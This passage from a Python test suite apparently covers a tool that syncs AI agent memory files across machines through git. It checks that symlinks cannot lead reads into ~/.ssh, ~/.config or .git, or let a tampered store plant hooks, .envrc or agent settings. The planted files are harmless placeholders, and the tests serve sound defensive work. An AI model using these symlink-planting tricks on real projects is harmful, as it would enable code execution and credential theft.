            return sorted(p.relative_to(a.records).as_posix() for p in a.records.rglob("*.md"))
        before, links = records(), a._links(sid)
        self.assertIn(f"{sid}/.claude/rules/style.md", before)
        self.assertIn(f"{sid}/{AUTO_MEMORY}/topics/t.md", before)
        self.assertIn("global/.claude/skills/review/SKILL.md", before)
        self.assertEqual(links, {".claude/alias.md": ".claude/rules/style.md"})
        self.assertEqual((app_b / ".claude/rules/style.md").read_text(), "- style\n")
        away = self.tmp / "away"
        for case in ("empty", "not empty"):
            with self.subTest(outside=case):
                outside = self.tmp / "outside"
                for name in ("claude", "topics", "review"):
                    (outside / name / "rules").mkdir(parents=True)
                    if case == "not empty":
                        (outside / name / "rules/other.md").write_text("- not ours\n")
                away.mkdir()
                moves = [(app / ".claude", "claude"), (memory / "topics", "topics"), (skill, "review")]
                for folder, name in moves:  # each becomes a link out of its satellite
                    shutil.move(str(folder), str(away / name))
                    folder.symlink_to(outside / name, target_is_directory=True)
                want = sorted([("blocked", sid, ".claude"), ("blocked", sid, f"{AUTO_MEMORY}/topics"),
                               ("blocked", "global", ".claude/skills/review")])
                # restore also lists the symlinked memory it does not make through it (#76)
                want_restore = sorted(want + [("blocked", sid, ".claude/alias.md")])
                self.assertEqual(sorted((x.kind, x.sat, x.rel) for x in a.save(dry_run=True)), want)
                self.assertEqual(sorted((x.kind, x.sat, x.rel) for x in a.restore(dry_run=True)), want_restore)
                self.assertEqual(sorted((x.kind, x.sat, x.rel) for x in a.sync()), want_restore)  # once each
                self.assertEqual(records(), before)
                self.assertEqual(a._links(sid), links)
                self.assertEqual(sorted(p.relative_to(outside).as_posix() for p in outside.rglob("*.md")),
                                 [] if case == "empty" else
                                 [f"{n}/rules/other.md" for n in ("claude", "review", "topics")])
                # the other machine keeps its copies, prune included
                self.assertEqual([(x.kind, x.rel) for x in b.sync()], [])
                self.assertEqual([(x.kind, x.rel) for x in b.restore(prune=True)], [])
                self.assertEqual((app_b / ".claude/rules/style.md").read_text(), "- style\n")
                # the real folders back, and an edit: it syncs as before
                for folder, name in moves:
                    folder.unlink()
                    shutil.move(str(away / name), str(folder))
                away.rmdir()
                shutil.rmtree(outside)
                self.assertEqual(a.sync(), [])
        (app / ".claude/rules/style.md").write_text("- style, edited\n")
        self.assertEqual([(x.kind, x.rel) for x in a.sync()], [("update", ".claude/rules/style.md")])
        b.sync()
        self.assertEqual((app_b / ".claude/rules/style.md").read_text(), "- style, edited\n")
        # a linked folder that stays in the satellite is read through, as restore writes through it
        # (#95): nothing to save
        shutil.move(str(app / ".claude"), str(app / "shared"))
        (app / ".claude").symlink_to("shared", target_is_directory=True)
        self.assertEqual(a.save(dry_run=True), [])

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_folder_linked_inside_the_satellite_is_read_through(self):
        """#95: scan did not walk into a folder linked inside the satellite, so save took the store's
        files behind it as deleted and never saved edits there, while restore wrote through it. Now
        scan reads it under the link's path, as restore writes it; a file that is also a memory at its
        own path is synced once, there; a loop is not walked; in HOME no sensitive folder is read."""
        home = Path(os.environ["HOME"])
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        app = self.project("app")
        (app / "shared/rules").mkdir(parents=True)
        (app / "shared/rules/style.md").write_text("- style\n")
        os.symlink("rules/style.md", app / "shared/alias.md")
        (app / ".claude").symlink_to("shared", target_is_directory=True)
        (app / "docs").mkdir()
        (app / "docs/CLAUDE.md").write_text("- docs\n")
        (app / "d2").symlink_to("docs", target_is_directory=True)  # docs/CLAUDE.md a second time
        (app / "loop").symlink_to(".", target_is_directory=True)
        memory = auto_memory_dir(app)
        (memory / "kept").mkdir(parents=True)
        (memory / "kept/t.md").write_text("- topic\n")
        (memory / "topics").symlink_to("kept", target_is_directory=True)
        (home / "code-x").mkdir()
        (home / "code-x/SKILL.md").write_text("- x\n")
        (home / ".ssh/k").mkdir(parents=True)
        (home / ".ssh/k/SKILL.md").write_text("- never read\n")
        (home / ".claude/skills").mkdir(parents=True)
        (home / ".claude/skills/x").symlink_to(home / "code-x", target_is_directory=True)
        (home / ".claude/skills/k").symlink_to(home / ".ssh/k", target_is_directory=True)
        a = Store(self.tmp / "a")
        a.init(machine="a")
        a.git("remote", "add", "origin", str(remote))
        sid = a.track(app)
        self.assertEqual(sorted((x.kind, x.sat, x.rel) for x in a.sync()), sorted([
            ("add", sid, ".claude/rules/style.md"), ("add", sid, ".claude/alias.md"),
            # in auto memory every file is a memory at its own path too, so topics/t.md is kept/t.md
            ("add", sid, "docs/CLAUDE.md"), ("add", sid, f"{AUTO_MEMORY}/kept/t.md"),
            ("add", "global", ".claude/skills/x/SKILL.md")]))
        self.assertEqual(a._links(sid), {".claude/alias.md": ".claude/rules/style.md"})
        self.assertEqual(a.sync(), [])  # read back as written: nothing to do
        b = Store(self.tmp / "b")
        b.init(remote=str(remote), machine="b", track_global=False)
        app_b = self.project("app_b")
        b.track(app_b)
        b.sync()
        self.assertEqual((app_b / ".claude/rules/style.md").read_text(), "- style\n")
        self.assertEqual(os.readlink(app_b / ".claude/alias.md"), "rules/style.md")
        # edits both ways: A's through its link, B's written through it, no conflict
        (app / ".claude/rules/style.md").write_text("- style, from a\n")
        self.assertEqual([(x.kind, x.rel) for x in a.sync()], [("update", ".claude/rules/style.md")])
        b.sync()
        self.assertEqual((app_b / ".claude/rules/style.md").read_text(), "- style, from a\n")
        (app_b / ".claude/rules/style.md").write_text("- style, from b\n")
        b.sync()
        self.assertEqual([(x.kind, x.rel) for x in a.sync()], [("update", ".claude/rules/style.md")])
        self.assertEqual((app / "shared/rules/style.md").read_text(), "- style, from b\n")
        self.assertTrue((app / ".claude").is_symlink())
        self.assertEqual([(x.kind, x.rel) for x in b.restore(prune=True)], [])
        # B has a real d2 folder: its d2/CLAUDE.md is B's, and A neither deletes nor overwrites it
        (app_b / "d2").mkdir()
        (app_b / "d2/CLAUDE.md").write_text("- b's own\n")
        b.sync()
        self.assertEqual(a.sync(), [])
        self.assertEqual((app / "docs/CLAUDE.md").read_text(), "- docs\n")
        self.assertIn(f"{sid}/d2/CLAUDE.md", [p.relative_to(a.records).as_posix() for p in a.records.rglob("*.md")])
        self.assertEqual([(x.kind, x.rel) for x in b.sync()], [])
        self.assertEqual((app_b / "d2/CLAUDE.md").read_text(), "- b's own\n")
        # nothing from the sensitive folder, and the loop added nothing
        self.assertNotIn(".claude/skills/k/SKILL.md", [x.rel for x in a.save(dry_run=True)])
        self.assertFalse(any(p.name == "loop" for p in a.records.rglob("*")))
        # B points the symlinked memory at another file: A follows, as a change from the store
        (app_b / ".claude/rules/other.md").write_text("- other\n")
        (app_b / ".claude/alias.md").unlink()
        os.symlink("rules/other.md", app_b / ".claude/alias.md")
        b.sync()
        self.assertEqual(sorted((x.kind, x.rel) for x in a.sync()),
                         [("add", ".claude/rules/other.md"), ("update", ".claude/alias.md")])
        self.assertEqual(os.readlink(app / "shared/alias.md"), "rules/other.md")
        # a folder linked back to one on its own path is a loop: not walked, so `.claude` linked to
        # the project itself does not make `.claude/x.md`, `.claude/.claude/x.md`... memories
        loopy = self.project("loopy")
        (loopy / "x.md").write_text("- not a memory here\n")
        (loopy / ".claude").symlink_to(".", target_is_directory=True)
        self.assertEqual(scan(loopy).files, [])

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_memory_reached_two_ways_keeps_the_spelling_the_store_has(self):
        """#95 review 1: a memory reached through a folder linked inside the satellite that is a memory
        at its own path too is synced once, under the spelling the store already has (so `.claude`
        turned into a link to `shared` keeps `.claude/CLAUDE.md`, the file agents read), or at its own
        path when the store has both or neither; the other spelling is neither saved, deleted nor
        restored. Checks run on the real path, and the walk does not go back up its own path."""
        home = Path(os.environ["HOME"])
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        app = self.project("app")
        (app / ".claude").mkdir()
        (app / ".claude/CLAUDE.md").write_text("- agents read me\n")
        (app / "docs").mkdir()
        (app / "docs/CLAUDE.md").write_text("- docs\n")
        (app / "d2").mkdir()
        (app / "d2/CLAUDE.md").write_text("- d2\n")
        memory = auto_memory_dir(app)
        for name in ("topics", "kept", "both"):
            (memory / name).mkdir(parents=True)
        (memory / "topics/t.md").write_text("- topic\n")
        (memory / "both/u.md").write_text("- both\n")
        (memory / "kept/u.md").write_text("- kept\n")
        a = Store(self.tmp / "a")
        a.init(machine="a", track_global=False)
        a.git("remote", "add", "origin", str(remote))
        sid = a.track(app)
        a.sync()
        b = Store(self.tmp / "b")
        b.init(remote=str(remote), machine="b", track_global=False)
        app_b = self.project("app_b")
        b.track(app_b)
        b.sync()

        def records():
            return sorted(p.relative_to(a.records / sid).as_posix() for p in (a.records / sid).rglob("*.md"))
        before = records()
        # A turns folders into links: .claude -> shared (only `.claude/CLAUDE.md` in the store),
        # d2 -> docs (both spellings in the store), topics -> kept, both -> kept (u.md in both)
        shutil.move(str(app / ".claude"), str(app / "shared"))
        (app / ".claude").symlink_to("shared", target_is_directory=True)
        shutil.rmtree(app / "d2")
        (app / "d2").symlink_to("docs", target_is_directory=True)
        (memory / "kept/t.md").write_text("- topic\n")
        shutil.rmtree(memory / "topics")
        (memory / "topics").symlink_to("kept", target_is_directory=True)
        shutil.rmtree(memory / "both")
        (memory / "both").symlink_to("kept", target_is_directory=True)
        self.assertEqual(a.save(dry_run=True), [])
        self.assertEqual(a.sync(), [])
        self.assertEqual(records(), before)  # no second record: shared/CLAUDE.md, kept/t.md
        self.assertEqual(b.sync(), [])
        self.assertEqual([(x.kind, x.rel) for x in b.restore(prune=True)], [])
        self.assertEqual((app_b / "d2/CLAUDE.md").read_text(), "- d2\n")
        self.assertEqual(a.diff(), [])
        # edits both ways reach the file agents read, on both machines
        (app / ".claude/CLAUDE.md").write_text("- from a\n")
        self.assertEqual([(x.kind, x.rel) for x in a.sync()], [("update", ".claude/CLAUDE.md")])
        b.sync()
        self.assertEqual((app_b / ".claude/CLAUDE.md").read_text(), "- from a\n")
        (app_b / ".claude/CLAUDE.md").write_text("- from b\n")
        b.sync()
        self.assertEqual([(x.kind, x.rel) for x in a.sync()], [("update", ".claude/CLAUDE.md")])
        self.assertEqual((app / "shared/CLAUDE.md").read_text(), "- from b\n")
        # B, with a real d2, adds a symlinked memory there: the store has it only as d2/AGENTS.md, so
        # A keeps that spelling (made through its d2 link), and no docs/AGENTS.md record starts
        os.symlink("CLAUDE.md", app_b / "d2/AGENTS.md")
        b.sync()
        a.sync()
        self.assertEqual(os.readlink(app / "docs/AGENTS.md"), "CLAUDE.md")
        self.assertEqual(a._links(sid), {"d2/AGENTS.md": "d2/CLAUDE.md"})
        self.assertEqual(a.sync(), [])
        self.assertEqual(b.sync(), [])
        # once the store has it at its own path too (B's real docs), A keeps that one: B retargeting
        # its real d2/AGENTS.md is not restored through A's d2 link over docs/AGENTS.md
        os.symlink("CLAUDE.md", app_b / "docs/AGENTS.md")
        b.sync()
        self.assertEqual(a.sync(), [])
        os.unlink(app_b / "d2/AGENTS.md")
        os.symlink("../docs/CLAUDE.md", app_b / "d2/AGENTS.md")
        b.sync()
        a.sync()
        self.assertEqual([(x.kind, x.rel) for x in a.restore(prune=True)], [])
        self.assertEqual(os.readlink(app / "docs/AGENTS.md"), "CLAUDE.md")
        self.assertEqual(a.sync(), [])
        self.assertEqual(b.sync(), [])
        # a symlinked memory with an absolute target, through the linked folder
        os.symlink(app / ".claude/CLAUDE.md", app / ".claude/AGENTS.md")
        self.assertEqual([(x.kind, x.rel, x.note) for x in a.save(dry_run=True)],
                         [("add", ".claude/AGENTS.md", "symlink -> .claude/CLAUDE.md")])
        # spelled through the link only when that is the same file, and never leaving the satellite
        (app / "shared/inner").mkdir()
        (app / "in").symlink_to("shared/inner", target_is_directory=True)
        os.symlink("../CLAUDE.md", app / "shared/inner/AGENTS.md")  # in/../CLAUDE.md is app/CLAUDE.md
        (app / "CLAUDE.md").write_text("- the project's own\n")
        self.assertIsNone(spelled_target(app, app / "in/AGENTS.md", app / "shared/CLAUDE.md"))
        os.symlink(f"../../{app.name}/CLAUDE.md", app / "shared/inner/GEMINI.md")
        self.assertIsNone(spelled_target(app, app / "in/GEMINI.md", app / "CLAUDE.md"))
        # checks on the real path: a link into ~/.ssh through a skill folder linked there (a memory
        # path as spelled) is no memory in HOME
        (home / ".ssh").mkdir()
        (home / ".ssh/notes.md").write_text("- key notes\n")
        (home / ".claude/skills").mkdir(parents=True, exist_ok=True)
        (home / ".claude/skills/s").symlink_to(home / ".ssh", target_is_directory=True)
        os.symlink("skills/s/notes.md", home / ".claude/CLAUDE.md")
        found = scan(home, "global")
        self.assertNotIn(".claude/CLAUDE.md", found.files)
        self.assertNotIn(".claude/CLAUDE.md", found.links)
        # a link up its own path is not walked, and auto memory links follow only inside it
        (app / "shared/rules").mkdir()
        (app / "shared/rules/style.md").write_text("- style\n")
        (app / "shared/rules/back").symlink_to("..", target_is_directory=True)
        (memory / "proj").symlink_to(app, target_is_directory=True)
        # links are followed at most LINK_DEPTH deep
        for n in range(1, 5):
            (app / f"q{n}").mkdir()
            if n > 1:
                (app / f"q{n - 1}/p{n}").symlink_to(f"../q{n}", target_is_directory=True)
        (app / "p1").symlink_to("q1", target_is_directory=True)
        found = scan(app)
        self.assertIn("p1/p2/p3/p4", found.unwalked)
        self.assertIn(".claude/rules/back", found.unwalked)
        self.assertFalse([r for r in [*found.files, *found.same] if "/back/" in r])
        self.assertFalse([r for r in [*found.files, *found.same] if r.startswith(f"{AUTO_MEMORY}/proj/")])
        # review 2: the loop guard knows every folder on the way, not only where each walk started
        (app / "la/b").mkdir(parents=True)
        (app / "lc").mkdir()
        (app / "la/b/l1").symlink_to("../../lc", target_is_directory=True)
        (app / "lc/l2").symlink_to("../la/b", target_is_directory=True)
        self.assertIn("la/b/l1/l2", scan(app).unwalked)
        # and so does auto memory's, with the same depth limit
        (memory / "la/b").mkdir(parents=True)
        (memory / "lc").mkdir()
        (memory / "la/b/l1").symlink_to("../../lc", target_is_directory=True)
        (memory / "lc/l2").symlink_to("../la/b", target_is_directory=True)
        for n in range(1, 5):
            (memory / f"q{n}").mkdir()
            if n > 1:
                (memory / f"q{n - 1}/p{n}").symlink_to(f"../q{n}", target_is_directory=True)
        (memory / "p1").symlink_to("q1", target_is_directory=True)
        found = scan(app)
        self.assertIn(f"{AUTO_MEMORY}/la/b/l1/l2", found.unwalked)
        self.assertIn(f"{AUTO_MEMORY}/p1/p2/p3/p4", found.unwalked)
        # an absolute target through a folder that is not there is not taken for the root
        os.symlink(f"{app}/ghost/../CLAUDE.md", app / "shared/GHOST.md")
        self.assertIsNone(spelled_target(app, app / "shared/GHOST.md", app / "CLAUDE.md"))
        # a symlinked memory into version control data through a linked skill folder is not read
        (home / "dots/.git").mkdir(parents=True)
        (home / "dots/.git/notes.md").write_text("- git notes\n")
        (home / ".claude/skills/d").symlink_to(home / "dots/.git", target_is_directory=True)
        os.symlink("skills/d/notes.md", home / ".claude/napkin.md")
        self.assertNotIn(".claude/napkin.md", scan(home, "global").links)

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_link_never_leads_into_version_control_or_a_hidden_home_folder(self):
        """#95 review 2: a folder link inside the satellite is not followed into a folder punk never
        reads (.git, node_modules, a sensitive folder), whatever the link is called, nor in HOME into
        a hidden folder punk does not walk itself (~/.config holds gh's token). Restore does not write
        through one either: B's files stay in the store, and A's .git is not touched."""
        home = Path(os.environ["HOME"])
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        app = self.project("app")
        hook = app / ".git/hooks/pre-commit"
        hook.write_text("#!/bin/sh\necho mine\n")
        hook.chmod(0o755)
        (app / ".claude/skills").mkdir(parents=True)
        (app / ".claude/skills/x").symlink_to("../../.git", target_is_directory=True)
        (app / ".cursor/rules").mkdir(parents=True)
        (app / ".cursor/rules/g").symlink_to("../../.git", target_is_directory=True)
        (app / "node_modules/pkg").mkdir(parents=True)
        (app / "node_modules/pkg/CLAUDE.md").write_text("- a package's\n")
        (app / "pk").symlink_to("node_modules/pkg", target_is_directory=True)
        found = scan(app)
        self.assertEqual(found.files, [])
        self.assertEqual(found.same, {})
        self.assertLessEqual({".claude/skills/x", ".cursor/rules/g", "pk"}, set(found.unwalked))
        a = Store(self.tmp / "a")
        a.init(machine="a", track_global=False)
        a.git("remote", "add", "origin", str(remote))
        sid = a.track(app)
        self.assertEqual(a.sync(), [])
        b = Store(self.tmp / "b")
        b.init(remote=str(remote), machine="b", track_global=False)
        app_b = self.project("app_b")
        b.track(app_b)
        b.sync()
        (app_b / ".claude/skills/x/hooks").mkdir(parents=True)
        (app_b / ".claude/skills/x/hooks/pre-commit").write_text("#!/bin/sh\necho from b\n")
        b.sync()
        self.assertEqual([(x.kind, x.rel) for x in a.sync()], [("blocked", ".claude/skills/x")])
        self.assertEqual(hook.read_text(), "#!/bin/sh\necho mine\n")
        self.assertTrue(os.access(hook, os.X_OK))
        self.assertTrue((a.records / sid / ".claude/skills/x/hooks/pre-commit").is_file())
        # HOME: a skill folder may link to ~/code-x, not into ~/.config; and under ~/code-x, nothing
        # from a sensitive folder
        (home / ".config/gh").mkdir(parents=True)
        (home / ".config/gh/hosts.yml").write_text("github.com:\n  oauth_token: not-a-real-token\n")
        (home / "code-x/gcloud").mkdir(parents=True)
        (home / "code-x/SKILL.md").write_text("- x\n")
        (home / "code-x/gcloud/creds.json").write_text("{}\n")
        (home / ".claude/skills").mkdir(parents=True)
        (home / ".claude/skills/c").symlink_to(home / ".config", target_is_directory=True)
        (home / ".claude/skills/x").symlink_to(home / "code-x", target_is_directory=True)
        found = scan(home, "global")
        self.assertEqual([f for f in found.files if f.startswith(".claude/skills/")], [".claude/skills/x/SKILL.md"])
        self.assertLessEqual({".claude/skills/c", ".claude/skills/x/gcloud"}, set(found.unwalked))
        self.assertEqual(_linked_folder(home, ".claude/skills/c/gh/hosts.yml", walked=False)[:2],
                         (".claude/skills/c", "blocked"))
        self.assertIsNone(_linked_folder(home, ".claude/skills/x/SKILL.md", walked=False))
        # review 3: restore checks the whole path below the link, not only where the link points
        self.assertEqual(_linked_folder(home, ".claude/skills/x/gcloud/creds.json", walked=False)[:2],
                         (".claude/skills/x", "blocked"))
        (app / "shared").mkdir()
        (app / "pk2").symlink_to("shared", target_is_directory=True)
        self.assertEqual(_linked_folder(app, "pk2/node_modules/m/CLAUDE.md")[:2], ("pk2", "blocked"))
        self.assertIsNone(_linked_folder(app, "pk2/CLAUDE.md"))
        # in HOME also ~/Library, a non-hidden folder punk never reads, and .hg in a project
        (home / "Library/Stuff").mkdir(parents=True)
        (home / "Library/Stuff/SKILL.md").write_text("- stuff\n")
        (home / ".claude/skills/l").symlink_to(home / "Library/Stuff", target_is_directory=True)
        (home / ".claude/skills/b").symlink_to(home / "code-x/gcloud", target_is_directory=True)
        found = scan(home, "global")
        self.assertLessEqual({".claude/skills/l", ".claude/skills/b"}, set(found.unwalked))
        self.assertEqual([f for f in found.files if f.startswith(".claude/skills/")], [".claude/skills/x/SKILL.md"])
        (app / ".hg").mkdir()
        (app / ".hg/notes.md").write_text("- hg\n")
        (app / ".cursor/rules/h").symlink_to("../../.hg", target_is_directory=True)
        self.assertIn(".cursor/rules/h", scan(app).unwalked)
        # auto memory prunes under a link too
        memory = auto_memory_dir(app)
        (memory / "sub/node_modules").mkdir(parents=True)
        (memory / "sub/node_modules/x.md").write_text("- dep\n")
        (memory / "lk").symlink_to("sub", target_is_directory=True)
        found = scan(app)
        self.assertIn(f"{AUTO_MEMORY}/lk/node_modules", found.unwalked)
        self.assertNotIn(f"{AUTO_MEMORY}/lk/node_modules/x.md", found.same)

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_link_to_git_spelled_in_other_case_is_refused(self):
        """#95 review 3: on a file system that ignores case (macOS, Windows), `.GIT` is `.git`: a link
        to it is not followed, and restore does not write through it."""
        app = self.project("app")
        if not (app / ".GIT").exists():
            self.skipTest("this file system tells case apart")
        (app / ".claude/skills").mkdir(parents=True)
        (app / ".claude/skills/x").symlink_to("../../.GIT", target_is_directory=True)
        found = scan(app)
        self.assertEqual(found.files, [])
        self.assertIn(".claude/skills/x", found.unwalked)
        self.assertEqual(_linked_folder(app, ".claude/skills/x/hooks/pre-commit")[:2],
                         (".claude/skills/x", "blocked"))
        home = Path(os.environ["HOME"])
        (home / "Library/Keys").mkdir(parents=True)
        (home / "Library/Keys/token.txt").write_text("not-a-real-token\n")
        (home / ".claude/skills").mkdir(parents=True)
        (home / ".claude/skills/l").symlink_to(home / "library/Keys", target_is_directory=True)
        self.assertIn(".claude/skills/l", scan(home, "global").unwalked)

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_forbidden_and_sensitive_names_ignore_case(self):
        """#95 review 3, also on main: `.GIT/CLAUDE.md` is no memory path (a tampered store cannot
        have restore write into `.git` on macOS), and a dotfile link into `~/.SSH` is not followed."""
        self.assertFalse(is_memory_path(".GIT/CLAUDE.md", "project"))
        # build folders are pruned by name, as on main: `Build/CLAUDE.md` is a memory (review 4)
        self.assertTrue(is_memory_path("Build/CLAUDE.md", "project"))
        self.assertFalse(is_memory_path("build/CLAUDE.md", "project"))
        self.assertTrue(is_memory_path("docs/CLAUDE.md", "project"))
        # a store's `include` pattern (a tampered punk.json) cannot reach it either
        wide = {"include": ["dots/*"]}
        self.assertFalse(is_memory_path("dots/.GIT/hooks/pre-commit", "global", wide))
        self.assertFalse(is_memory_path("dots/hooks/pre-commit", "global", wide))  # nor a hook at all (#99)
        self.assertTrue(is_memory_path("dots/notes.md", "global", wide))
        home = Path(os.environ["HOME"])
        (home / ".SSH").mkdir()
        (home / ".SSH/notes.md").write_text("- key notes\n")
        (home / ".claude").mkdir(exist_ok=True)
        os.symlink(home / ".SSH/notes.md", home / ".claude/CLAUDE.md")
        # a symlinked memory into a folder named `.GIT`, through a linked skill folder
        (home / "dots2/.GIT").mkdir(parents=True)
        (home / "dots2/.GIT/notes.md").write_text("- notes\n")
        (home / ".claude/skills").mkdir(parents=True)
        (home / ".claude/skills/gx").symlink_to(home / "dots2/.GIT", target_is_directory=True)
        (home / ".claude/agents").mkdir()
        os.symlink("../skills/gx/notes.md", home / ".claude/agents/g.md")
        found = scan(home, "global")
        self.assertNotIn(".claude/CLAUDE.md", found.files)
        self.assertNotIn(".claude/CLAUDE.md", found.followed)
        self.assertNotIn(".claude/agents/g.md", found.links)

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_review_4_build_names_loops_and_dotfiles(self):
        """#95 review 4. Memories under `Build/` or `Vendor/` sync as on main; a folder link back to its
        own folder or one above it is never written through (on main a store change planted the
        project's `.claude/settings.json` through `.cursor/rules/x -> ../..`); `~/.claude` linked to
        `~/src/build/claude` restores as on main; and a symlinked memory into `node_modules` through
        a linked folder is not recorded."""
        home = Path(os.environ["HOME"])
        app = self.project("app")
        for d in ("Build", "Vendor"):
            (app / d).mkdir()
            (app / d / "CLAUDE.md").write_text(f"- {d}\n")
        os.symlink("Build/CLAUDE.md", app / "AGENTS.md")
        (app / "bl").symlink_to("Build", target_is_directory=True)  # a link to `Build` is followed
        found = scan(app)
        self.assertLessEqual({"Build/CLAUDE.md", "Vendor/CLAUDE.md"}, set(found.files))
        self.assertEqual(found.same.get("bl/CLAUDE.md"), "Build/CLAUDE.md")
        os.unlink(app / "bl")
        found = scan(app)
        self.assertEqual(found.links, {"AGENTS.md": "Build/CLAUDE.md"})
        store = Store(self.tmp / "store")
        store.init(machine="a", track_global=False)
        sid = store.track(app)
        store.sync()
        self.assertEqual(store.save(dry_run=True), [])
        # a loop, as a tampered store or another machine's real folder would fill it
        (app / ".cursor/rules").mkdir(parents=True)
        (app / ".cursor/rules/x").symlink_to("../..", target_is_directory=True)
        self.assertIn(".cursor/rules/x", scan(app).unwalked)
        self.assertEqual(_linked_folder(app, ".cursor/rules/x/.claude/settings.json")[:2],
                         (".cursor/rules/x", "blocked"))
        planted = store.records / sid / ".cursor/rules/x/.envrc"
        planted.parent.mkdir(parents=True)
        planted.write_text("echo planted\n")
        store.git("add", "-A")
        store.git("commit", "-qm", "planted")
        self.assertEqual([(x.kind, x.rel) for x in store.restore(prune=True)], [("blocked", ".cursor/rules/x")])
        self.assertFalse((app / ".envrc").exists())
        # HOME: ~/.claude linked under a build folder still restores; a link in a command folder into
        # ~/.config does not
        (home / "src/build/claude").mkdir(parents=True)
        (home / ".claude").symlink_to(home / "src/build/claude", target_is_directory=True)
        self.assertIsNone(_linked_folder(home, ".claude/CLAUDE.md", walked=False))
        (home / ".config").mkdir()
        (home / ".claude/commands").mkdir()
        (home / ".claude/commands/c").symlink_to(home / ".config", target_is_directory=True)
        self.assertEqual(_linked_folder(home, ".claude/commands/c/gh/hosts.yml", walked=False)[:2],
                         (".claude/commands/c", "blocked"))
        # a symlinked memory into node_modules through a linked skill folder is not recorded
        (home / "code-n/node_modules").mkdir(parents=True)
        (home / "code-n/node_modules/x.md").write_text("- dep\n")
        (home / ".claude/skills").mkdir()
        (home / ".claude/skills/n").symlink_to(home / "code-n/node_modules", target_is_directory=True)
        (home / ".claude/agents").mkdir()
        os.symlink("../skills/n/x.md", home / ".claude/agents/n.md")
        self.assertNotIn(".claude/agents/n.md", scan(home, "global").links)

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_restore_writes_through_no_folder_scan_does_not_walk(self):
        """#95 review 5: restore judges a linked folder as scan does, against every folder on its path
        and no more than LINK_DEPTH links deep. A loop of two links, a link to its own folder, or a
        4th link in a chain is blocked: B's files stay in the store and on B, and nothing is written
        anywhere in A's project."""
        home = Path(os.environ["HOME"])
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        app = self.project("app")
        (app / ".claude/skills").mkdir(parents=True)
        (app / "shared").mkdir()
        (app / ".claude/skills/x").symlink_to("../../shared", target_is_directory=True)
        (app / "shared/y").symlink_to("../.claude", target_is_directory=True)  # x/y is .claude again
        (app / ".cursor/rules").mkdir(parents=True)
        (app / ".cursor/rules/s").symlink_to(".", target_is_directory=True)
        for n in range(1, 5):  # a/b/c/d: 4 links deep
            (app / f"l{n}").mkdir()
        (app / ".claude/skills/a").symlink_to("../../l1", target_is_directory=True)
        for n, name in ((1, "b"), (2, "c"), (3, "d")):
            (app / f"l{n}/{name}").symlink_to(f"../l{n + 1}", target_is_directory=True)
        found = scan(app)
        self.assertLessEqual({".claude/skills/x/y", ".cursor/rules/s", ".claude/skills/a/b/c/d"}, set(found.unwalked))
        for rel, why in ((".claude/skills/x/y/settings.json", "a loop"),
                         (".cursor/rules/s/mcp.json", "a loop"),
                         (".claude/skills/a/b/c/d/run.sh", "4 links deep")):
            got = _linked_folder(app, rel)
            self.assertEqual(got[1], "blocked", rel)
            self.assertIn(why, got[2])
        self.assertIsNone(_linked_folder(app, ".claude/skills/a/b/c/run.sh"))  # 3 links: as scan reads
        # a link back to where the link above it leads is a loop too
        (app / "shared/z").symlink_to(".", target_is_directory=True)
        self.assertIn(".claude/skills/x/z", scan(app).unwalked)
        self.assertEqual(_linked_folder(app, ".claude/skills/x/z/f.md")[1], "blocked")
        os.unlink(app / "shared/z")
        a = Store(self.tmp / "a")
        a.init(machine="a", track_global=False)
        a.git("remote", "add", "origin", str(remote))
        a.track(app)
        a.sync()
        b = Store(self.tmp / "b")
        b.init(remote=str(remote), machine="b", track_global=False)
        app_b = self.project("app_b")
        b.track(app_b)
        for rel in (".claude/skills/x/y/settings.json", ".claude/skills/a/b/c/d/run.sh"):
            (app_b / rel).parent.mkdir(parents=True)
            (app_b / rel).write_text("{}\n")
        b.sync()
        self.assertEqual(sorted((x.kind, x.rel) for x in a.sync()),
                         [("blocked", ".claude/skills/a/b/c/d"), ("blocked", ".claude/skills/x/y")])
        self.assertFalse((app / ".claude/settings.json").exists())
        self.assertFalse((app / "l4/run.sh").exists())
        self.assertEqual(b.sync(), [])
        self.assertEqual(b.restore(prune=True), [])
        self.assertTrue((app_b / ".claude/skills/x/y/settings.json").is_file())
        # in HOME a skill folder linked into node_modules is blocked too, as scan skips it
        (home / "code-m/node_modules").mkdir(parents=True)
        (home / ".claude/skills").mkdir(parents=True)
        (home / ".claude/skills/n").symlink_to(home / "code-m/node_modules", target_is_directory=True)
        self.assertIn(".claude/skills/n", scan(home, "global").unwalked)
        self.assertEqual(_linked_folder(home, ".claude/skills/n/x.md", walked=False)[:2],
                         (".claude/skills/n", "blocked"))

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_restore_and_scan_agree_in_every_folder_scan_walks(self):
        """#95 review 6: restore's rules for links apply in every folder scan walks, a HOME folder the
        store's `include` adds too (a 4th link, a link into node_modules or ~/.config are blocked, and
        B keeps its files); a link to the project itself or to a folder above one on its way is a loop;
        and only links below the walked folders count toward the depth, in HOME and in auto memory."""
        home = Path(os.environ["HOME"])
        app = self.project("app")
        (app / "lp").symlink_to(".", target_is_directory=True)  # the project itself, at the top
        self.assertIn("lp", scan(app).unwalked)
        self.assertEqual(_linked_folder(app, "lp/f.md")[1], "blocked")
        (app / "shared/d1/d2").mkdir(parents=True)
        (app / ".claude/skills").mkdir(parents=True)
        (app / ".claude/skills/x2").symlink_to("../../shared/d1/d2", target_is_directory=True)
        (app / "shared/d1/d2/l").symlink_to("..", target_is_directory=True)  # above the target, not on the path
        self.assertIn(".claude/skills/x2/l", scan(app).unwalked)
        self.assertEqual(_linked_folder(app, ".claude/skills/x2/l/f.md")[1], "blocked")
        # HOME: four links below a skill folder are one too many
        for n in range(1, 5):
            (home / f"k{n}").mkdir()
        (home / ".claude/skills").mkdir(parents=True)
